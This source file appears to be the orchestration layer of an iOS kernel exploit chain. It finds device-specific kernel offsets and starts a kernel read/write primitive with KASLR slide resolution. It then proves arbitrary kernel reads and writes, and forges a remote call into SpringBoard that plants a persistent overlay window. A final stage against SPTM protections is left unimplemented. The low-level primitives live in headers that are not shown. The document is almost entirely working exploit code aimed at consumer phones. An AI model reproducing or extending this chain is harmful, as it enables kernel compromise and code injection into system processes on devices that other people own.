#import "chain_run.h"

#import "krw.h"
#import "krw_private.h"
#import "krw_util.h"
#import "offsets.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <sys/sysctl.h>

// ---------------------------------------------------------------------------
// Kernel scratch map used by the Terminus write machinery. Constants are
// taken from krw_internal.h and krw_ane_write.m. Offsets are bytes from the
// derived scratch base (layout.scratchBase + slide; the range is 0x3000).
//
//   0x160  exact-bind vector            0x700  exact state cells (stride 0x10)
//   0x800  child A cell                 0xa00  child B cell
//   0xc00  aux cell                     0x2500 zero-redirect procedure
//   0x2620 zero-redirect vector         0x2640 zero-redirect descriptor (+0x78)
//   0x2748 exact descriptor vector      0x2810 reversible scratch (span 0x40)
//   0x2880 bind sentinel vector         0x28a0 sentinel descriptor
//   0x2920 sentinel metadata            0x2980 exact log vector
//   0x29d0 exact log buffer             0x2b38 fake procedure
//   0x2d30 fake context                 0x2e10 state vector
//   0x2e80 exact descriptor             0x2ef8 metadata vector
//   0x2f00 metadata                     0x2f58 triples
//
// The write proof below uses 0x1000, the middle of the unused gap between
// the 0xc00 aux cell and the 0x2500 zero-redirect procedure. The public API
// serializes all access, so no machinery can touch this cell mid-proof. The
// proof restores the cell's original value before reporting success.
// ---------------------------------------------------------------------------
static const uint64_t kWriteProofScratchOffset = 0x1000;
static const uint64_t kWriteProofProbe = UINT64_C(0xDEADBEEFC0FFEE12);

// ---------------------------------------------------------------------------
// SPTM primitive registry. A stage may only proceed when a row exists for the
// exact machine/build. This app ships no SPTM section yet, so the table holds
// only the terminator row. When a published SPTM primitive is bound for a
// device family, add its row and implement the apply step before enabling
// the stage; until then the stage fails here with a real capability error.
// ---------------------------------------------------------------------------
typedef struct {
    const char* machine;
    const char* build;
    const char* primitive;
} SptmRow;

static const SptmRow kSptmRows[] = {
    { NULL, NULL, NULL }, // terminator: no SPTM primitive is bound in this build
};

static BOOL SptmLookup(const char* machine, const char* build, const SptmRow** row) {
    for (size_t i = 0; i < sizeof(kSptmRows) / sizeof(kSptmRows[0]); ++i) {
        if (!kSptmRows[i].machine) return NO;
        if (strcmp(kSptmRows[i].machine, machine) == 0 && strcmp(kSptmRows[i].build, build) == 0) {
            *row = &kSptmRows[i];
            return YES;
        }
    }
    return NO;
}

// ---------------------------------------------------------------------------

static NSString* sysctl_string(const char* name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData* data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    return [[NSString alloc] initWithBytes:data.mutableBytes length:size - 1 encoding:NSUTF8StringEncoding];
}

NSString* ChainStageName(ChainStage stage) {
    switch (stage) {
        case ChainStageEnv: return @"1. ENV / offsets lookup";
        case ChainStageKrwInit: return @"2. KRW init (ANE trigger + KASLR)";
        case ChainStageKernelRead: return @"3. Kernel read proof";
        case ChainStageKernelWrite: return @"4. Kernel write proof";
        case ChainStageOverlay: return @"5. Remote overlay proof (SpringBoard)";
        case ChainStageSptm: return @"6. SPTM";
        case ChainStageCleanup: return @"7. Cleanup (krw_deinit)";
        default: return @"?";
    }
}

void ChainRun(void (^onEvent)(ChainEventKind, ChainStage, NSString*), void (^completion)(BOOL)) {
    void (^emit)(ChainEventKind, ChainStage, NSString*) = [onEvent copy];
    void (^finish)(BOOL) = [completion copy];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        // All stage state lives here so every exit path shares one cleanup.
        BOOL initCalled = NO;   // krw_init was invoked; teardown may be needed
        BOOL sessionOK = NO;    // krw_init returned KRWStatusOK
        BOOL readOK = NO;
        BOOL writeOK = NO;
        BOOL overlayOK = NO;
        BOOL sptmHalted = NO;
        BOOL cleanupOK = NO;
        KRWInfo info = {0};
        KRWKernelLayout layout;
        memset(&layout, 0, sizeof(layout));
        // Strong locals are initialized with the rest of the stage state so
        // no control-flow jump can ever bypass their ARC initialization.
        NSString* rcError = nil;
        NSError* rcCallError = nil;

        // -- Stage 1: ENV / offsets lookup -----------------------------------
        emit(ChainEventStageStarted, ChainStageEnv, @"reading hw.machine / kern.osversion");
        NSString* machine = sysctl_string("hw.machine") ?: @"";
        NSString* build = sysctl_string("kern.osversion") ?: @"";
        char reason[256] = {0};
        if (krw_offsets_find(machine.UTF8String, build.UTF8String, &layout, reason, sizeof(reason)) != 0) {
            emit(ChainEventStageFailed, ChainStageEnv,
                 [NSString stringWithFormat:@"%@ (%@/%@)",
                  reason[0] ? [NSString stringWithUTF8String:reason] : @"unsupported machine/build",
                  machine, build]);
            emit(ChainEventStageSkipped, ChainStageKrwInit, @"no session to initialize");
            emit(ChainEventStageSkipped, ChainStageKernelRead, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageKernelWrite, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageCleanup, @"no session was started");
            finish(NO);
            return;
        }
        if (krw_offsets_validate(&layout, reason, sizeof(reason)) != 0) {
            emit(ChainEventStageFailed, ChainStageEnv,
                 [NSString stringWithFormat:@"offset table failed validation: %s", reason]);
            emit(ChainEventStageSkipped, ChainStageKrwInit, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageKernelRead, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageKernelWrite, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageCleanup, @"no session was started");
            finish(NO);
            return;
        }
        emit(ChainEventStagePassed, ChainStageEnv,
             [NSString stringWithFormat:@"%@/%@ — static base %#llx, image %#llx bytes, scratch %#llx",
              machine, build, layout.staticKernelBase, layout.imageSize, layout.scratchBase]);

        // Stages 2-6 run inside a do/while(0) so failure paths can `break`
        // into the shared cleanup below. Forward `goto`s are not usable here:
        // ARC rejects a goto that would cross initialized locals or block
        // literals capturing them (clang: "jump enters lifetime of block
        // which strongly captures a variable").
        do {
        // -- Stage 2: KRW init (ANE trigger + KASLR resolution) --------------
        emit(ChainEventStageStarted, ChainStageKrwInit, @"initializing kernel read/write");
        initCalled = YES;
        int status = krw_init(^(NSString* line) {
            emit(ChainEventLog, ChainStageKrwInit, line);
        });
        if (status != KRWStatusOK) {
            NSString* err = krw_last_error() ?: @"unknown error";
            emit(ChainEventStageFailed, ChainStageKrwInit, [NSString stringWithFormat:@"krw_init failed: %@", err]);
            emit(ChainEventStageSkipped, ChainStageKernelRead, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageKernelWrite, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        sessionOK = YES;
        info = krw_info();
        krw_resolved_layout(&layout);
        emit(ChainEventStagePassed, ChainStageKrwInit,
             [NSString stringWithFormat:@"primitive active — slide %#llx, kernel base %#llx",
              info.kernelSlide, info.kernelBase]);

        // -- Stage 3: kernel read proof --------------------------------------
        emit(ChainEventStageStarted, ChainStageKernelRead,
             [NSString stringWithFormat:@"reading 4 bytes at kernel base %#llx", info.kernelBase]);
        uint32_t magic = 0;
        int r = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic));
        if (r != KRWStatusOK || magic != MH_MAGIC_64) {
            emit(ChainEventStageFailed, ChainStageKernelRead,
                 [NSString stringWithFormat:@"read failed or bad magic: magic=%#x status=%d error=%@",
                  magic, r, krw_last_error()]);
            emit(ChainEventStageSkipped, ChainStageKernelWrite, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        readOK = YES;
        emit(ChainEventStagePassed, ChainStageKernelRead,
             [NSString stringWithFormat:@"read %#x == MH_MAGIC_64 — kernel memory readable", magic]);

        // -- Stage 4: kernel write proof (scratch cell, fully restored) ------
        emit(ChainEventStageStarted, ChainStageKernelWrite, @"selecting scratch proof cell");
        uint64_t scratchBase = 0;
        if (__builtin_add_overflow(layout.scratchBase, info.kernelSlide, &scratchBase) ||
            __builtin_add_overflow(scratchBase, kWriteProofScratchOffset, &scratchBase) ||
            !krw_is_kernel_range(scratchBase, sizeof(uint64_t))) {
            emit(ChainEventStageFailed, ChainStageKernelWrite, @"scratch cell address derivation failed");
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        uint64_t original = 0;
        int rr = krw_kreadbuf(scratchBase, &original, sizeof(original));
        if (rr != KRWStatusOK) {
            emit(ChainEventStageFailed, ChainStageKernelWrite,
                 [NSString stringWithFormat:@"scratch read failed: status=%d error=%@", rr, krw_last_error()]);
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        emit(ChainEventLog, ChainStageKernelWrite,
             [NSString stringWithFormat:@"cell %#llx holds %#llx", scratchBase, original]);
        int w = krw_kwrite64(scratchBase, kWriteProofProbe); // readback-verified inside krw
        uint64_t readback = 0;
        int rr2 = (w == KRWStatusOK) ? krw_kreadbuf(scratchBase, &readback, sizeof(readback)) : w;
        if (w != KRWStatusOK || rr2 != KRWStatusOK || readback != kWriteProofProbe) {
            emit(ChainEventStageFailed, ChainStageKernelWrite,
                 [NSString stringWithFormat:@"write/readback failed: write=%d read=%d readback=%#llx error=%@",
                  w, rr2, readback, krw_last_error()]);
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        int w2 = krw_kwrite64(scratchBase, original); // restore the cell
        uint64_t restored = 0;
        int rr3 = (w2 == KRWStatusOK) ? krw_kreadbuf(scratchBase, &restored, sizeof(restored)) : w2;
        if (w2 != KRWStatusOK || rr3 != KRWStatusOK || restored != original) {
            emit(ChainEventStageFailed, ChainStageKernelWrite,
                 [NSString stringWithFormat:@"restore failed: write=%d read=%d restored=%#llx — cell may hold %#llx; a reboot restores all kernel state",
                  w2, rr3, restored, original]);
            emit(ChainEventStageSkipped, ChainStageOverlay, @"chain halted");
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        writeOK = YES;
        emit(ChainEventStagePassed, ChainStageKernelWrite,
             [NSString stringWithFormat:@"wrote %#llx, readback matched, restored original %#llx at %#llx",
              kWriteProofProbe, original, scratchBase]);

        // -- Stage 5: Remote overlay proof (RemoteCall into SpringBoard) -----
        // Must run while the kernel session is still active. The overlay window
        // is installed inside SpringBoard through a forged dispatch, so it stays
        // on screen after this app exits — that persistence is the proof of a
        // kernel write reaching another process's UI. A full reboot is required
        // before the next run; if worker I/O ends up quarantined after a failed
        // attempt, that is reported explicitly instead of being hidden.
        emit(ChainEventStageStarted, ChainStageOverlay, @"resolving SpringBoard target");
        if (!RCDemoResolveTarget(&rcError)) {
            emit(ChainEventStageFailed, ChainStageOverlay,
                 [NSString stringWithFormat:@"target resolution failed: %@", rcError ?: @"unknown error"]);
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        emit(ChainEventLog, ChainStageOverlay, @"SpringBoard resolved; forging dispatch for overlay install");
        BOOL rcOK = krw_duo_remote_call(^(NSString* line) {
            emit(ChainEventLog, ChainStageOverlay, line);
        }, &rcCallError);
        if (!rcOK) {
            NSString* note = rcCallError.localizedDescription ?: @"remote call failed";
            if (krw_duo_worker_io_quarantined()) {
                note = [note stringByAppendingString:@" — worker I/O quarantined; reboot the device before the next run"];
            }
            emit(ChainEventStageFailed, ChainStageOverlay, note);
            emit(ChainEventStageSkipped, ChainStageSptm, @"chain halted");
            break;
        }
        overlayOK = YES;
        emit(ChainEventStagePassed, ChainStageOverlay,
             @"overlay window installed inside SpringBoard — it persists after this app exits");

        // -- Stage 6: SPTM ----------------------------------------------------
        // Reached only with proven kernel R/W. The registry lookup below is
        // this build's real failure path: no SPTM primitive is bound yet.
        const SptmRow* sptmRow = NULL;
        emit(ChainEventStageStarted, ChainStageSptm,
             [NSString stringWithFormat:@"querying SPTM registry for %@/%@", machine, build]);
        if (SptmLookup(machine.UTF8String, build.UTF8String, &sptmRow)) {
            // Unreachable while kSptmRows holds only the terminator row.
            emit(ChainEventStageFailed, ChainStageSptm,
                 @"registry row found but no SPTM apply step is implemented for it");
        } else {
            emit(ChainEventLog, ChainStageSptm, @"lookup result: no row — this app ships no SPTM section");
            emit(ChainEventStageFailed, ChainStageSptm,
                 [NSString stringWithFormat:@"no SPTM primitive is bound for %@/%@ — the chain cannot continue past kernel R/W until an SPTM primitive is added",
                  machine, build]);
        }
        sptmHalted = YES;
        } while (0);

        // -- Stage 7: cleanup -------------------------------------------------
        if (!initCalled) {
            // Unreachable: every initCalled == NO path above returns early.
            finish(NO);
            return;
        }
        emit(ChainEventStageStarted, ChainStageCleanup,
             sessionOK ? @"kernel session is active; restoring socket queue state"
                       : @"finishing incomplete init cleanup");
        int d = krw_deinit();
        cleanupOK = (d == KRWStatusOK);
        emit(cleanupOK ? ChainEventStagePassed : ChainEventStageFailed, ChainStageCleanup,
             cleanupOK ? @"teardown complete — kernel state restored"
                       : [NSString stringWithFormat:@"deinit failed: %@", krw_last_error()]);
        finish(readOK && writeOK && overlayOK && sptmHalted && cleanupOK);
    });
}